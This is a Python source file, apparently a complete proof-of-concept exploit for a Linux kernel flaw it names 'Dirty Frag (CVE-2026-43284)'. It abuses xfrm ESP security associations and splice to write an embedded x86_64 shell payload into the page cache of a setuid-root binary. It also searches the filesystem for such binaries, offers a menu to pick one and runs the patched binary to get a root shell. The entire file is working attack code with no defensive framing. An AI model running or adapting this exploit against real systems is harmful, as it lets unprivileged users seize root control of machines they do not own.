import argparse
import ctypes
import fcntl
import os
import platform
import socket
import stat
import struct
import sys
import time

libc = ctypes.CDLL(None, use_errno=True)

CLONE_NEWUSER = 0x10000000
CLONE_NEWNET = 0x40000000
SIOCGIFFLAGS = 0x8913
SIOCSIFFLAGS = 0x8914
IFF_UP = 0x0001
IFF_RUNNING = 0x0040
SOL_UDP = 17
UDP_ENCAP = 100
UDP_ENCAP_ESPINUDP = 2
SPLICE_F_MOVE = 1
AF_NETLINK = 16
NETLINK_XFRM = 6
SOL_NETLINK = 270
NETLINK_EXT_ACK = 11
NLM_F_REQUEST = 0x01
NLM_F_ACK = 0x04
NLMSG_ERROR = 0x02
XFRM_MSG_NEWSA = 16
XFRM_MODE_TRANSPORT = 0
XFRM_STATE_ESN = 128
XFRM_INF = 0xFFFFFFFFFFFFFFFF
XFRMA_ALG_CRYPT = 2
XFRMA_ENCAP = 4
XFRMA_ALG_AUTH_TRUNC = 20
XFRMA_REPLAY_ESN_VAL = 23
AF_INET = 2
SOCK_DGRAM = 2
SOCK_RAW = 3
IPPROTO_ESP = 50
ENC_PORT = 4500
SEQ_VAL = 200
REPLAY_SEQ = 100
PATCH_OFFSET = 0
PAYLOAD_LEN = 192

SHELL_ELF = bytes([
    0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x02, 0x00, 0x3e, 0x00, 0x01, 0x00, 0x00, 0x00, 0x78, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x38, 0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x01, 0x00, 0x00, 0x00, 0x05, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x40, 0x00, 0x00, 0x00, 0x00, 0x00,
    0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0xb8, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    0x00, 0x10, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x31, 0xff, 0x31, 0xf6, 0x31, 0xc0, 0xb0, 0x6a,
    0x0f, 0x05, 0xb0, 0x69, 0x0f, 0x05, 0xb0, 0x74, 0x0f, 0x05, 0x6a, 0x00, 0x48, 0x8d, 0x05, 0x12,
    0x00, 0x00, 0x00, 0x50, 0x48, 0x89, 0xe2, 0x48, 0x8d, 0x3d, 0x12, 0x00, 0x00, 0x00, 0x31, 0xf6,
    0x6a, 0x3b, 0x58, 0x0f, 0x05, 0x54, 0x45, 0x52, 0x4d, 0x3d, 0x78, 0x74, 0x65, 0x72, 0x6d, 0x00,
    0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
])

libc.splice.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_int,
                        ctypes.c_void_p, ctypes.c_size_t, ctypes.c_uint]
libc.splice.restype = ctypes.c_ssize_t
libc.vmsplice.argtypes = [ctypes.c_int, ctypes.c_void_p,
                          ctypes.c_ulong, ctypes.c_uint]
libc.vmsplice.restype = ctypes.c_ssize_t


class IoVec(ctypes.Structure):
    _fields_ = [("base", ctypes.c_void_p), ("len", ctypes.c_size_t)]


def fail(message):
    raise RuntimeError(message)


def check(ret, what):
    if ret < 0:
        err = ctypes.get_errno()
        fail("%s: %s" % (what, os.strerror(err)))
    return ret


def pad4(size):
    return (size + 3) & ~3


def netlink_attr(kind, data):
    raw = struct.pack("<HH", 4 + len(data), kind) + data
    return raw + b"\x00" * (pad4(len(raw)) - len(raw))


def build_sa(spi, seq_hi):
    info = bytearray(224)
    struct.pack_into(">I", info, 0, 0x7F000001)
    struct.pack_into(">I", info, 16, 0x7F000001)
    struct.pack_into("<H", info, 40, AF_INET)
    info[42] = 32
    info[43] = 32
    struct.pack_into(">I", info, 56, 0x7F000001)
    struct.pack_into(">I", info, 72, spi)
    info[76] = IPPROTO_ESP
    struct.pack_into(">I", info, 80, 0x7F000001)
    for offset in (96, 104, 112, 120):
        struct.pack_into("<Q", info, offset, XFRM_INF)
    struct.pack_into("<I", info, 204, 0)
    struct.pack_into("<I", info, 208, 0x1234)
    struct.pack_into("<H", info, 212, AF_INET)
    info[214] = XFRM_MODE_TRANSPORT
    info[215] = 0
    info[216] = XFRM_STATE_ESN

    auth = bytearray(72 + 32)
    auth[0:13] = b"hmac(sha256)\x00"
    struct.pack_into("<I", auth, 64, 32 * 8)
    struct.pack_into("<I", auth, 68, 128)
    auth[72:104] = b"\xAA" * 32

    crypt = bytearray(68 + 16)
    crypt[0:9] = b"cbc(aes)\x00"
    struct.pack_into("<I", crypt, 64, 16 * 8)
    crypt[68:84] = b"\xBB" * 16

    encap = struct.pack("<H", UDP_ENCAP_ESPINUDP)
    encap += struct.pack(">HH", ENC_PORT, ENC_PORT)
    encap += b"\x00" * 16
    encap += b"\x00" * (24 - len(encap))

    esn = struct.pack("<IIIIII", 1, 0, REPLAY_SEQ, 0, seq_hi, 32) + b"\x00" * 4

    attrs = b"".join([
        netlink_attr(XFRMA_ALG_AUTH_TRUNC, bytes(auth)),
        netlink_attr(XFRMA_ALG_CRYPT, bytes(crypt)),
        netlink_attr(XFRMA_ENCAP, encap),
        netlink_attr(XFRMA_REPLAY_ESN_VAL, esn),
    ])
    body = bytes(info) + attrs
    header = struct.pack("<IHHII", 16 + len(body), XFRM_MSG_NEWSA,
                         NLM_F_REQUEST | NLM_F_ACK, 1, os.getpid())
    return header + body


def extack_message(reply):
                                                                            
                                                                   
    offset = 16 + 4 + 16
    while offset + 4 <= len(reply):
        length, kind = struct.unpack_from("<HH", reply, offset)
        if length < 4:
            break
        if kind == 1:
            return reply[offset + 4:offset + length].rstrip(b"\x00").decode(
                "utf-8", "replace")
        offset += (length + 3) & ~3
    return ""


def add_sa(spi, seq_hi):
    sock = socket.socket(AF_NETLINK, SOCK_RAW, NETLINK_XFRM)
    try:
        sock.bind((0, 0))
        sock.setsockopt(SOL_NETLINK, NETLINK_EXT_ACK, 1)
        sock.send(build_sa(spi, seq_hi))
        reply = sock.recv(4096)
    finally:
        sock.close()
    length, kind, flags, seq, pid = struct.unpack_from("<IHHII", reply, 0)
    if kind == NLMSG_ERROR:
        error = struct.unpack_from("<i", reply, 16)[0]
        if error:
            detail = extack_message(reply)
            if detail:
                fail("xfrm SA %#x: %s (%s)" % (spi, os.strerror(-error),
                                               detail))
            fail("xfrm SA %#x: %s" % (spi, os.strerror(-error)))
    return 0


def write_proc(path, value):
    with open(path, "w") as handle:
        handle.write(value)


def lo_up():
    sock = socket.socket(socket.AF_INET, SOCK_DGRAM)
    try:
        ifr = bytearray(40)
        ifr[0:3] = b"lo\x00"
        fcntl.ioctl(sock.fileno(), SIOCGIFFLAGS, ifr)
        flags = struct.unpack_from("<h", ifr, 16)[0]
        struct.pack_into("<h", ifr, 16, flags | IFF_UP | IFF_RUNNING)
        fcntl.ioctl(sock.fileno(), SIOCSIFFLAGS, ifr)
    finally:
        sock.close()


def enter_namespaces():
    real_uid = os.getuid()
    real_gid = os.getgid()
    check(libc.unshare(CLONE_NEWUSER | CLONE_NEWNET), "unshare")
    try:
        write_proc("/proc/self/setgroups", "deny")
    except OSError:
        pass
    write_proc("/proc/self/uid_map", "0 %d 1" % real_uid)
    write_proc("/proc/self/gid_map", "0 %d 1" % real_gid)
    lo_up()


def splice_write(path, offset, spi):
    receiver = socket.socket(socket.AF_INET, SOCK_DGRAM)
    sender = socket.socket(socket.AF_INET, SOCK_DGRAM)
    try:
        receiver.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        receiver.bind(("127.0.0.1", ENC_PORT))
        receiver.setsockopt(SOL_UDP, UDP_ENCAP,
                            struct.pack("<i", UDP_ENCAP_ESPINUDP))
        sender.connect(("127.0.0.1", ENC_PORT))
        target = os.open(path, os.O_RDONLY)
        read_end, write_end = os.pipe()
        try:
            header = struct.pack(">II", spi, SEQ_VAL) + b"\xCC" * 16
            header_buf = ctypes.create_string_buffer(header, len(header))
            iovec = IoVec(ctypes.cast(header_buf, ctypes.c_void_p), len(header))
            wrote = check(libc.vmsplice(write_end, ctypes.byref(iovec), 1, 0),
                          "vmsplice")
            if wrote != len(header):
                fail("vmsplice wrote %d bytes" % wrote)
            source_offset = ctypes.c_longlong(offset)
            moved = check(libc.splice(target, ctypes.byref(source_offset),
                                      write_end, None, 16, SPLICE_F_MOVE),
                          "splice file")
            if moved != 16:
                fail("splice file moved %d bytes" % moved)
            check(libc.splice(read_end, None, sender.fileno(), None,
                              24 + 16, SPLICE_F_MOVE), "splice socket")
            time.sleep(0.15)
        finally:
            os.close(target)
            os.close(read_end)
            os.close(write_end)
    finally:
        receiver.close()
        sender.close()


def corrupt(path):
    for index in range(PAYLOAD_LEN // 4):
        spi = 0xDEADBE10 + index
        word = SHELL_ELF[index * 4:index * 4 + 4]
        seq_hi = struct.unpack(">I", word)[0]
        add_sa(spi, seq_hi)
    for index in range(PAYLOAD_LEN // 4):
        spi = 0xDEADBE10 + index
        splice_write(path, PATCH_OFFSET + index * 4, spi)


def verify(path):
    target = os.open(path, os.O_RDONLY)
    try:
        data = os.pread(target, PAYLOAD_LEN, PATCH_OFFSET)
    finally:
        os.close(target)
    return data == SHELL_ELF


def suid_files():
    skip = {"/proc", "/sys", "/dev", "/run"}
    found = []
    for root, dirs, files in os.walk("/", topdown=True, onerror=lambda e: None):
        dirs[:] = [d for d in dirs if os.path.join(root, d) not in skip]
        for name in files:
            path = os.path.join(root, name)
            try:
                info = os.lstat(path)
            except OSError:
                continue
            if not stat.S_ISREG(info.st_mode):
                continue
            if not (info.st_mode & stat.S_ISUID):
                continue
            if info.st_uid != 0:
                continue
            found.append((path, info.st_mode & 0o7777))
    return sorted(found)


def ask_target(found):
    if not found:
        fail("no setuid-root files found")
    print("setuid-root files:")
    for index, (path, mode) in enumerate(found, 1):
        print("  %2d) %s  (%o)" % (index, path, mode))
    while True:
        answer = input("select target [1-%d] (q to quit): " % len(found)).strip()
        if answer.lower() in ("q", "quit", ""):
            sys.exit(1)
        try:
            choice = int(answer)
        except ValueError:
            continue
        if 1 <= choice <= len(found):
            return found[choice - 1][0]


def execute_target(path):
    try:
        os.execv(path, [path])
    except OSError as error:
        fail("exec %s: %s" % (path, error))


def main():
    parser = argparse.ArgumentParser(
        description="Dirty Frag (CVE-2026-43284) xfrm-ESP page-cache write PoC")
    parser.add_argument("--target", help="setuid-root file to overwrite")
    parser.add_argument("--list", action="store_true",
                        help="list setuid-root files and exit")
    parser.add_argument("--selftest", action="store_true",
                        help="install one xfrm SA and exit")
    args = parser.parse_args()

    if platform.machine() not in ("x86_64", "amd64"):
        fail("payload is x86_64 only")
    if os.geteuid() == 0:
        fail("already root; nothing to do")

    if args.selftest:
        child = os.fork()
        if child == 0:
            enter_namespaces()
            add_sa(0xDEADBE10, 0x41424344)
            os._exit(0)
        _, status = os.waitpid(child, 0)
        if os.WIFEXITED(status) and os.WEXITSTATUS(status) == 0:
            print("selftest ok")
            return
        fail("selftest failed")

    found = suid_files()
    if args.list:
        for path, mode in found:
            print("%s  (%o)" % (path, mode))
        return

    target = args.target or ask_target(found)
    info = os.lstat(target)
    if not (info.st_mode & stat.S_ISUID) or info.st_uid != 0:
        fail("%s is not setuid-root" % target)
    if not os.access(target, os.R_OK):
        fail("%s is not readable" % target)

    print("[*] target: %s" % target)
    child = os.fork()
    if child == 0:
        try:
            enter_namespaces()
            corrupt(target)
        except Exception as error:
            print("[!] %s" % error, file=sys.stderr)
            os._exit(2)
        os._exit(0)

    _, status = os.waitpid(child, 0)
    if not (os.WIFEXITED(status) and os.WEXITSTATUS(status) == 0):
        fail("corruption stage failed")

    if not verify(target):
        fail("post-write verification failed")

    print("[+] page cache patched: %s" % target)
    print("[*] page cache is dirty; drop caches or reboot after the shell")
    print("[*] executing target")
    execute_target(target)


if __name__ == "__main__":
    try:
        main()
    except RuntimeError as error:
        print("[!] %s" % error, file=sys.stderr)
        sys.exit(1)
    except KeyboardInterrupt:
        sys.exit(130)
